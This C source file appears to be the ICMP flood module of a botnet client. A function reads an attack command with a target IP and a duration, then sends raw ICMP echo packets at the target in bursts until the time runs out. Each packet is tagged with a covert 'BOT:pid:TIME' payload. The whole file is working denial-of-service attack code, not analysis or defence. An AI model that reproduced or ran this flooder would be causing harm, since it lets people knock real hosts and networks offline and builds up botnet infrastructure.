#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>
#include <arpa/inet.h>
#include <time.h>
#include "../attack_parser.h"
#include "../network/raw_socket.h"

void execute_icmp_attack(const AttackCommand* cmd) {
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    if (sock < 0) return;
    
    struct sockaddr_in dest;
    memset(&dest, 0, sizeof(dest));
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = cmd->target_ip;
    
    time_t start = time(NULL);
    int packet_count = 0;
    
    while (time(NULL) - start < cmd->duration) {
        for (int i = 0; i < 100; i++) {
            send_icmp_tunnel_packet(sock, &dest);
            packet_count++;
        }
        usleep(100000);
    }
    close(sock);
}

void send_icmp_tunnel_packet(int sock, struct sockaddr_in* dest) {
    char packet[1024];
    struct iphdr *ip = (struct iphdr*)packet;
    struct icmphdr *icmp = (struct icmphdr*)(packet + sizeof(*ip));
    
    ip->version = 4;
    ip->ihl = 5;
    ip->tos = 0;
    ip->tot_len = htons(sizeof(*ip) + sizeof(*icmp) + 32);
    ip->id = htons(rand() % 65535);
    ip->frag_off = 0;
    ip->ttl = 64;
    ip->protocol = IPPROTO_ICMP;
    ip->saddr = INADDR_ANY;
    ip->daddr = dest->sin_addr.s_addr;
    ip->check = 0;
    
    icmp->type = ICMP_ECHO;
    icmp->code = 0;
    icmp->un.echo.id = htons(getpid());
    icmp->un.echo.sequence = htons(rand() % 65535);
    icmp->checksum = 0;
    
    char covert_data[32];
    snprintf(covert_data, sizeof(covert_data), "BOT:%d:TIME:%ld", getpid(), time(NULL));
    memcpy(packet + sizeof(*ip) + sizeof(*icmp), covert_data, 32);
    
    icmp->checksum = calculate_checksum((uint16_t*)icmp, sizeof(*icmp) + 32);
    
    sendto(sock, packet, sizeof(*ip) + sizeof(*icmp) + 32, 0, (struct sockaddr*)dest, sizeof(*dest));
}
